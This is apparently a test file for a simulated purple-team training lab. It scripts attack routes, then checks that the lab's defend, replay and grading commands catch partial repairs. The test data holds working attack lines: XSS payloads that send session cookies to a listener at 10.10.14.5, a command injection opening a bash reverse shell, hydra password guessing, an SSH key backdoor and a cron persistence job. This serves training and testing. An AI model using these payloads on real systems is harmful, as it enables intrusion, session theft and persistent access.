/* Purple team missions beyond the taught route: other ways in, half repairs, and routes that cannot be repeated.
   node test/purple.mjs [-v] */
import './sql.mjs';
const { byId } = await import('../src/missions/missions.js');
const { newWorld } = await import('../src/engine/kit.js');
const { Shell } = await import('../src/engine/shell.js');
const { Progress } = await import('../src/missions/state.js');
const { strip } = await import('../src/engine/util.js');

const V = process.argv.includes('-v'),
  SHOP = 'http://shop.tayri.lab';
let bad = 0,
  n = 0;
const nap = (ms) => new Promise((r) => setTimeout(r, ms));

async function lab(id, name, play) {
  const m = byId(id),
    w = newWorld({ speed: 0.002 }),
    r = m.build(w),
    p = new Progress(w);
  await w.ready;
  const mk = () => new Shell(w, w.hosts[r.entry.host], r.entry.user, {}),
    sh = mk(),
    desk2 = mk();
  const on =
    (s) =>
    async (line, ...A) => {
      let out = '';
      const io = {
        out: (x) => (out += strip(String(x))),
        prompt: async () => A.shift() ?? null,
        clear() {},
        edit() {},
      };
      await Promise.race([s.exec(line, io), nap(4000)]);
      if (V) console.log(`$ ${line}\n${out}`);
      return out;
    };
  const must = (ok, t) => {
    n++;
    if (ok) return;
    bad++;
    console.log(`  [${id}, ${name}] ${t}`);
  };
  await play({ run: on(sh), second: on(desk2), must, w, m, p, P: w.purple, cookie: () => stolen(w) });
  w.dispose();
}
const stolen = async (w) => {
  for (let i = 0; i < 300; i++) {
    const c = w.purple.tape.map((r) => r.out.match(/session=([a-f0-9]{32})/)?.[1]).find(Boolean);
    if (c) return c;
    await nap(10);
  }
};
const STILL = /It still ends with/,
  HELD = /It is stopped before/;
const key = async ({ run }) => {
  await run(`curl -s -o deploy.key ${SHOP}/old/deploy.key`);
  await run('chmod 600 deploy.key');
  await run('ssh -i deploy.key deploy@shop.tayri.lab');
  await run('cat customers.csv');
};
const session = async ({ run, second, cookie }) => {
  second('python3 -m http.server 8000');
  await run(
    `curl -d "author=me" --data-urlencode "body=<script>fetch('http://10.10.14.5:8000/?'+document.cookie)</script>" ${SHOP}/reviews`,
  );
  await run(`curl -b "session=${await cookie()}" ${SHOP}/admin`);
};

await lab('pt-key', 'too early', async ({ run, must, P }) => {
  must(/finish the attack first/.test(await run('defend')), 'defend works before the attack is done');
  must(/first finish your attack/.test(await run('replay')), 'replay works before the attack is done');
  must(!/FLAG/.test(await run('labcheck')), 'labcheck gives the flag to the attacker');
  must(P.side === 'red', 'the side changed');
});
await lab('term-1', 'no attack here', async ({ run, must }) => {
  must(/you have not attacked/.test(await run('defend')), 'defend in an ordinary mission');
  must(/no attack to play back/.test(await run('replay')), 'replay in an ordinary mission');
});
await lab('pt-key', 'blocking the address', async (t) => {
  const { run, must, P, w } = t;
  await key(t);
  await run('defend');
  must(
    w.hosts.web01.procs.every((p) => !p.src),
    'the sessions of the attacker are still open',
  );
  await run('ssh ops@web01');
  for (const r of ['insert 1 deny from ' + P.ip, 'allow 22', 'allow 80', 'enable']) await run('sudo ufw ' + r);
  must(STILL.test(await run('replay')), 'blocking one address is enough');
  await run('sudo rm -r /var/www/shop/old');
  must(/stopped: no login key[^]*got a shell[^]*still ends/.test(await run('replay')), 'the stolen key is lost');
  must(!/FLAG/.test(await run('labcheck')), 'and gives the flag');
  must(w.hosts.web01.procs.filter((p) => p.src).length === 1, 'a replay throws you out, or leaves its sessions behind');
  await run('exit');
  await run('exit');
  must(/deploy\.key/.test(await run('ls')), 'exit does not lead back to the attacker');
});
await lab('pt-key', 'shutting everybody out', async (t) => {
  const { run, must } = t;
  await key(t);
  await run('defend');
  await run('ssh ops@web01');
  await run('sudo systemctl stop nginx');
  await run('sudo userdel -r deploy');
  must(HELD.test(await run('replay')), 'a stopped shop still leaks');
  const out = await run('labcheck');
  must(
    /\[fail\] the shop is open/.test(out) && /\[fail\] the key of the nightly/.test(out),
    'breaking the service passes',
  );
});
await lab('pt-session', 'only ending the session', async (t) => {
  const { run, must } = t;
  await session(t);
  const first = await run('defend');
  must(/http\.server[^]*got the session[^]*admin\n\s+got the customer export/.test(first), 'the listener is not shown');
  await run('ssh ops@web01');
  await run('sudo rm /var/lib/php/sessions/sess_*');
  await nap(40);
  must(STILL.test(await run('replay')), 'a new session is not stolen while the hole is open');
  await run("sudo sed -i 's/escape_html = no/escape_html = yes/' /etc/shop/shop.conf");
  await run('sudo systemctl restart nginx');
  await run('sudo rm /var/lib/php/sessions/sess_*');
  must(HELD.test(await run('replay')), 'both repairs together do not hold');
  must(
    t.m.steps.slice(0, 5).every((x) => x.check(t.p)),
    'a skipped attack step blocks the mission',
  );
  must(/FLAG/.test(await run('labcheck')), 'no flag after both repairs');
});
await lab('pt-session', 'another payload', async (t) => {
  const { run, second, cookie, must } = t;
  second('python3 -m http.server 9001');
  await run(
    `curl -d "author=me" --data-urlencode 'body=<img src=x onerror="new Image().src=\`http://10.10.14.5:9001/?c=\${document.cookie}\`">' ${SHOP}/reviews`,
  );
  const c = await cookie();
  must(c, 'an image with onerror does not work');
  await run(`curl -H "X: y" -b session=${c} ${SHOP}/admin`);
  must(/got the customer export/.test(await run('defend')), 'the route cannot be repeated');
});
await lab('pt-jump', 'guessing the password', async (t) => {
  const { run, must } = t;
  await run('hydra -l deploy -P /usr/share/wordlists/common.txt ssh://shop.tayri.lab');
  await run('ssh deploy@shop.tayri.lab', 'wrong', 'dragon2025');
  await run('ssh -i .ssh/files_key backup@files01');
  await run('cat /srv/payroll/*.csv');
  must(/got a shell on files01 as backup/.test(await run('defend')), 'a mistyped password breaks the replay');
  await run('ssh ops@files01');
  await run("sudo sed -i '/web01/d' /home/backup/.ssh/authorized_keys");
  must(HELD.test(await run('replay')), 'removing the key does not stop the jump');
  must(!/FLAG/.test(await run('labcheck')), 'but the port is still open');
});
await lab('pt-backdoor', 'a reverse shell and a cron job', async (t) => {
  const { run, second, must, m, p } = t;
  const listen = run('nc -lvnp 4444');
  await nap(30);
  await second(
    `curl --data-urlencode "host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'" ${SHOP}/admin/ping`,
  );
  await listen;
  await run('sudo -l');
  await run('echo "ssh-ed25519 KEY-learner me" | sudo tee -a /root/.ssh/authorized_keys');
  await second('ssh root@shop.tayri.lab');
  await second('cat /root/vault/cards.csv');
  await second('echo "* * * * * root /tmp/door" > /etc/cron.d/door');
  await second('exit');
  await second('ssh root@shop.tayri.lab');
  await second('cat /root/vault/cards.csv');
  must(
    m.steps.slice(0, 5).every((s) => s.check(p)),
    'the steps do not count: ' + m.steps.slice(0, 5).map((s) => !!s.check(p)),
  );
  must(/got a shell on web01 as www-data/.test(await second('defend')), 'the reverse shell is not repeated');
  await second('ssh ops@web01');
  await second("sudo sed -i 's/ping_tool = on/ping_tool = off/' /etc/shop/shop.conf");
  await second('sudo systemctl restart nginx');
  await second("sudo sed -i '/www-data/d' /etc/sudoers");
  await second("sudo sed -i '/KEY-learner/d' /root/.ssh/authorized_keys");
  must(
    /there is still a scheduled job in \/etc\/cron\.d\/door/.test(await second('labcheck')),
    'the cron job is missed',
  );
  await second('sudo rm /etc/cron.d/door');
  must(/FLAG/.test(await second('labcheck')), 'no flag when all is clean');
});
/* when the learner's own route cannot be repeated, the mission's route takes its place */
for (const [id, go] of [
  ['pt-key', key],
  ['pt-session', session],
  [
    'pt-jump',
    async ({ run }) => {
      await run('ssh deploy@shop.tayri.lab', 'dragon2025');
      await run('ssh -i .ssh/files_key backup@files01');
      await run('cat /srv/payroll/2026.csv');
    },
  ],
  [
    'pt-backdoor',
    async ({ run, must }) => {
      await run(
        `curl --data-urlencode 'host=x; echo "ssh-ed25519 KEY-learner me" | sudo tee -a /root/.ssh/authorized_keys' ${SHOP}/admin/ping`,
      );
      await run('ssh root@shop.tayri.lab');
      await run('cat /root/vault/cards.csv');
      must(/leave a second way in/.test(await run('defend')), 'no second door is needed');
      await run('echo "* * * * * root /tmp/door" > /etc/cron.d/door');
      await run('exit');
      await run('ssh root@shop.tayri.lab');
      await run('cat /root/vault/cards.csv');
    },
  ],
])
  await lab(id, 'a route that works once', async (t) => {
    await go(t);
    const prize = t.P.finds.find((f) => f.id === t.P.prize);
    t.P.tape = t.P.tape.filter((r) => prize.re.test(strip(r.out)) && (r.host = 'nowhere'));
    t.P.wait = () => '';
    const out = await t.run('defend');
    t.must(/works only once/.test(out) && t.P.runs.at(-1).ok, 'the shorter route does not work');
    t.must(STILL.test(await t.run('replay')), 'and cannot be repeated');
  });
console.log(bad ? `${bad} of ${n} checks failed` : `Purple team: ${n} checks ok`);
process.exit(bad ? 1 : 0);
